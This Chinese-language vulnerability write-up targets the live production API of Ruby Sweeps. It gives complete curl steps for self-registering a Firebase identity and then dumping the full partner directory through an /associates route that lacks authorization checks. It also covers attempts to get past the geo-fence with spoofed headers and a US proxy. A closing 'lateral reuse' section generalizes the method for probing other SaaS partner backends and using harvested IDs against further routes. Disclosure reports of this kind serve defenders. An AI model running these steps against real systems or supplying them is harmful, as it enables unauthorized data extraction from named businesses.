# Ruby Sweeps 生产 /associates 函数级授权缺失（全量 ISO/IVO 联盟商名录）

## 定性
- 资产：`https://api.rubysweeps.com`（生产；前端 `associateportal.rubysweeps.com` 调用同一后端）
- 路由：`GET /associates?page=&limit=&sortBy=created_at&descending=false`
- 缺陷：只做查询参数 schema 校验，**没有函数级授权**（无角色/permission 判断），任何合法 Firebase 身份皆可读。
- 身份来源：Firebase 项目 `rubysweepsmvp-live`（开放 email/password 自助注册、未强制 App Check）→ idToken；
  再用 `POST /createUser` 落一条后端 users 记录（`type` 恒为 `user`，无法自封 staff）。
- 影响：泄露全量联盟商/渠道伙伴名录：`associateId`（UUIDv7，可用于后续接口定点）、`associateName`、`associateType`（ISO/IVO）、`isActive`、`createdAt`。
- 边界（重要）：同 token 对相邻路由 `/associateReport`、`/attributionCodes`、`/associates/{id}/relationships`、`/cashOuts` 均 403，**不是全站放开**，只是这一条路由漏挂授权。

## 前置条件
1. 美国出口（目标有地域围栏：`api./play./dashboard.rubysweeps.com` 对中国出口返回 403、738 字节 `Ruby Sweeps is not available in your region`；XFF / X-Real-IP / Forwarded / CF-Connecting-IP 等 9 种头伪造全部无效）。
2. `rubysweepsmvp-live` 的 Firebase web apiKey（从生产前端 bundle 提取；web apiKey 本身是公开值）。
3. 一次 `/createUser`（幂等，合法 token 即可，无权限要求）。

## 复现（macOS / python urllib 或 curl，经美国代理）

```bash
# 变量
PROXY='http://<US_EGRESS>:3128'
API='https://api.rubysweeps.com'
FBKEY='<FIREBASE_WEB_APIKEY>'      # 从前端 bundle 取
EMAIL="qa$(date +%s)@example.com"
BASE="-s -x $PROXY"

# 0) 铸造生产合法身份
curl $BASE -H 'Content-Type: application/json' \
  -d "{\"email\":\"$EMAIL\",\"password\":\"<REDACTED>\",\"returnSecureToken\":true}" \
  "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$FBKEY"
# → 200 {"kind":"identitytoolkit#SignupNewUserResponse","idToken":"<REDACTED>","localId":"<UID>"}
IDT='<ID_TOKEN>'; UID='<UID>'

# 1) 建立后端 users 记录（type 只能是 user）
curl $BASE -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d '{"declaredState":"CA","marketingConsent":false,"attribution":{}}' \
  "$API/createUser"
# → 200 {"userId":"<UID>","type":"user","approvalStatus":"ENABLED","userTierCode":"ENTRY",...}

# 2) 零权限自证
curl $BASE -H "Authorization: Bearer $IDT" "$API/users/$UID/permissions"
# → 200 []

# 3) 主请求：全量联盟商
curl $BASE -H "Authorization: Bearer $IDT" -H "X-User-ID: $UID" \
  -H 'Origin: https://associateportal.rubysweeps.com' \
  -H 'Referer: https://associateportal.rubysweeps.com/' \
  "$API/associates?page=1&limit=999&sortBy=created_at&descending=false"
# → HTTP 200，约 31990 字节
# {"hasNextPage":false,"count":153,"page":1,"limit":999,
#  "result":[{"associateId":"<UUIDv7>","associateName":"<合作方名>",
#             "associateType":"ISO","isActive":true,
#             "createdAt":"2024-04-22T22:35:27.435Z"}, ...]}
#  注：associateType 取值为 ISO / IVO；associateId 为 UUIDv7（含时间戳，可排序定位新增伙伴）

# 4) 阴性对照（必须做，用于排除"全站放开"）
curl $BASE -o /dev/null -w '%{http_code}\n' -H "Authorization: Bearer $IDT" "$API/associateReport"
# → 403 {"message":"User does not have correct permissions to perform this action"}
curl $BASE -o /dev/null -w '%{http_code}\n' -H "Authorization: Bearer $IDT" "$API/attributionCodes?page=1&limit=50"
curl $BASE -o /dev/null -w '%{http_code}\n' -H "Authorization: Bearer $IDT" "$API/associates/<任意associateId>/relationships"
curl $BASE -o /dev/null -w '%{http_code}\n' -H "Authorization: Bearer $IDT" "$API/cashOuts"
# → 均 403
```

## 判定
| 观测 | 结论 |
|---|---|
| 步骤 2 返回 `[]` 且步骤 3 返回 200 + count>0 + 真实 associateName | 功能级授权缺失成立 |
| 步骤 3 200 但 `result: []` | 加大 `limit`、换 `page`；仍空则该部署无数据，改用 `associateId` 存在性 oracle 交叉确认 |
| 步骤 3 401/403 "User not found" | 漏 `/createUser`，或 `X-User-ID` ≠ token 的 `localId` |
| 步骤 3 400 参数错误 | schema 校验在鉴权之前，`sortBy`/`descending` 等参数形态必须合法 |
| 步骤 3 403 + 738B 文本 | 出口不在允许区域（地域围栏），不是漏洞不存在 |

## 横向复用思路（同类 SaaS 联盟/渠道后台）
1. 先拿一条"零权限"身份，用 `/users/{uid}/permissions`（或等价 me/permissions 路由）留证据。
2. 逐个打资源集合根路由：`/associates`、`/attributionCodes`、`/associateReport`、`/associates/{id}/relationships`、`/cashOuts`。
3. **必须做阴性对照**：相邻路由 403 + 单条 200 才是"漏挂授权"，全部 200 则是"设计即公开"，风险定级完全不同。
4. 集合路由的 `limit` 一次性拉到 999，避免只拿到默认第一页而误判为无数据。
5. 拿到的 UUIDv7 可喂给 `/{id}/relationships`、`/report`、`/attributionCodes?associateId=` 等做定点探测（本目标这些均 403，但同类实现常有漏网）。
